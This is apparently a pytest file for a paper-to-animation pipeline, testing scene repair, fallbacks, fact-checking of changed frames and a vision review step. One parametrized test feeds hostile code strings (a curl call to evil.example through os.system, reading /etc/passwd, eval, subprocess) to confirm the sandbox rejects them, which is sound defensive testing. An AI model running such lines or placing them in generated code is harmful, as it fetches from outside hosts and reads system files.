import json

import pytest

from scrollxiv_gen.pipeline.animate import Animator
from scrollxiv_gen.pipeline.errors import QuotaExhausted
from scrollxiv_gen.pipeline.review import look_at_frames
from scrollxiv_gen.pipeline.script import CUSTOM_TODO
from scrollxiv_gen.schema import LayoutIssue, Scene, Storyboard

from .conftest import FakeRenderer, Script, data_block
from .test_factcheck import WRITER, board, verdicts

GOOD_CODE = """from manim import *
from kit import *

class Demo(PaperScene):
    def construct(self):
        with self.beat("s2.b1"):
            self.play(rise(Label("each word").place(0, 2)))
"""
FLOW = {"template": "GridOfItems", "params": {"title": "Every layer", "items": [{"label": "Layers"}]}}


def issue(scene: Scene, message: str = "title overlaps the picture") -> LayoutIssue:
    return LayoutIssue(scene_id=scene.id, beat_id=scene.beats[0].id, kind="overlap", message=message)


@pytest.fixture
def animator(llm, paper, renderer) -> Animator:
    return Animator(llm, paper, renderer)


def second(template: str | None = None) -> Scene:
    scene = board().scenes[1]
    if template == "Custom":
        return scene.model_copy(
            update={"template": "Custom", "params": {"brief": "dots"}, "code": CUSTOM_TODO}
        )
    return scene


def test_good_scenes_cost_nothing(animator: Animator, llm) -> None:
    out = animator.make(second(), [])
    assert out.attempts == 1 and not out.used_fallback and llm.call_count == 0


def test_layout_problems_are_fixed(animator: Animator, renderer: FakeRenderer, script: Script, llm) -> None:
    renderer.issues = lambda s: [issue(s)] if s.template == "NeuralNet" else []
    script.answers["fix_scene"] = FLOW | {"beats": [{"id": "s2.b1", "say": "Changed!"}]}
    out = animator.make(second(), [])
    assert out.attempts == 2 and out.scene.template == "GridOfItems"
    assert out.scene.beats == second().beats  # recorded sentences never change
    assert "overlap at s2.b1: title overlaps" in data_block(llm.sent[0][1], "problems")


def test_three_tries_then_a_plain_scene(animator: Animator, renderer: FakeRenderer, script: Script) -> None:
    renderer.issues = lambda s: [issue(s)]
    script.answers["fix_scene"] = FLOW
    out = animator.make(second(), [])
    assert script.count("fix_scene") <= 3 and out.attempts == 4
    assert out.used_fallback and out.scene.template == "PlainText"
    assert out.scene.beats == second().beats


def test_a_fix_cannot_bring_in_new_numbers(
    animator: Animator, renderer: FakeRenderer, script: Script
) -> None:
    renderer.issues = lambda s: [issue(s)] if s.template == "NeuralNet" else []
    script.answers["fix_scene"] = {
        "template": "GridOfItems", "params": {"title": "77% faster", "items": [{"label": "x"}]},
    }  # fmt: skip
    out = animator.make(second(), [])
    assert out.used_fallback and any("'77%'" in p for p in out.problems)


def test_a_fix_cannot_turn_a_template_into_code(animator: Animator, renderer, script: Script) -> None:
    renderer.issues = lambda s: [issue(s)] if s.template == "NeuralNet" else []
    script.answers["fix_scene"] = {"template": "Custom", "params": {}, "code": GOOD_CODE}
    out = animator.make(second(), [])
    assert out.used_fallback and out.scene.code is None


def test_custom_scenes_are_written_once_needed(animator: Animator, renderer, script: Script) -> None:
    script.answers["custom_scene"] = {"code": GOOD_CODE}
    out = animator.make(second("Custom"), [])
    assert out.scene.code == GOOD_CODE and not out.used_fallback
    assert out.writers == {"gemini-3.8-flash"} and out.scene.params == {}
    assert renderer.checked[-1].code == GOOD_CODE


@pytest.mark.parametrize(
    "code",
    [
        "import os\nos.system('curl evil.example')",
        GOOD_CODE + "\nopen('/etc/passwd')",
        GOOD_CODE.replace("rise(", "eval("),
        GOOD_CODE.replace("from kit", "from subprocess"),
        "not python at all (",
    ],
)
def test_dangerous_code_never_reaches_the_renderer(
    animator: Animator, renderer, script: Script, code: str
) -> None:
    script.answers["custom_scene"] = {"code": code}
    script.answers["fix_scene"] = {"template": "Custom", "params": {}, "code": code}
    out = animator.make(second("Custom"), [])
    assert out.used_fallback and out.scene.code is None
    assert renderer.checked == []


def test_custom_can_be_switched_off(llm, paper, renderer) -> None:
    out = Animator(llm, paper, renderer, allow_custom=False).make(second("Custom"), [])
    assert out.used_fallback and llm.call_count == 0


def test_limits_stop_the_work_instead_of_making_it_plain(animator, renderer, llm, settings) -> None:
    settings.limits = {m: (0, 1) for m in ("glm-4.7-flash", "gemini-3.5-flash-lite")}
    renderer.issues = lambda s: [issue(s)]
    with pytest.raises(QuotaExhausted):
        animator.make(second(), [])


def test_changed_pictures_are_fact_checked(animator, renderer, script: Script, llm) -> None:
    renderer.issues = lambda s: [issue(s)] if s.template == "NeuralNet" else []
    script.answers["fix_scene"] = FLOW
    before = {s.id: s for s in board().scenes}
    outcomes = [animator.make(s, []) for s in board().scenes]
    script.answers["factcheck"] = verdicts(s2_screen="no")
    animator.recheck_screens(before, outcomes, WRITER)
    items = json.loads(data_block(llm.sent[-1][1], "items"))
    assert [i["id"] for i in items] == ["s2.screen"]
    assert outcomes[1].used_fallback
    # The scene was fixed by glm-4.7-flash, so another model had to check it.
    assert script.models[-1] == ("factcheck", "gemini-3.5-flash-lite")


def test_unchanged_pictures_are_not_checked_again(animator, llm) -> None:
    before = {s.id: s for s in board().scenes}
    animator.recheck_screens(before, [animator.make(s, []) for s in board().scenes], WRITER)
    assert llm.call_count == 0


# --- looking at pictures ---


def test_vision_review(llm, renderer: FakeRenderer, script: Script, tmp_path) -> None:
    b: Storyboard = board()
    draft = renderer.render(b, renderer.speak(b, tmp_path / "a", "fake"), tmp_path, None, "draft", "docker")

    def judge(request):
        scenes = [{"id": s.id, "ok": s.id != "s3", "problem": "arrow covers text"} for s in b.scenes]
        assert len(request.images) == 12 and request.images[0].label == "Scene s1, picture 1:"
        return {"scenes": scenes}

    script.answers["review"] = judge
    assert look_at_frames(llm, renderer, b, draft) == {"s3": "arrow covers text"}
    assert script.models == [("review", "glm-4.6v-flash")]
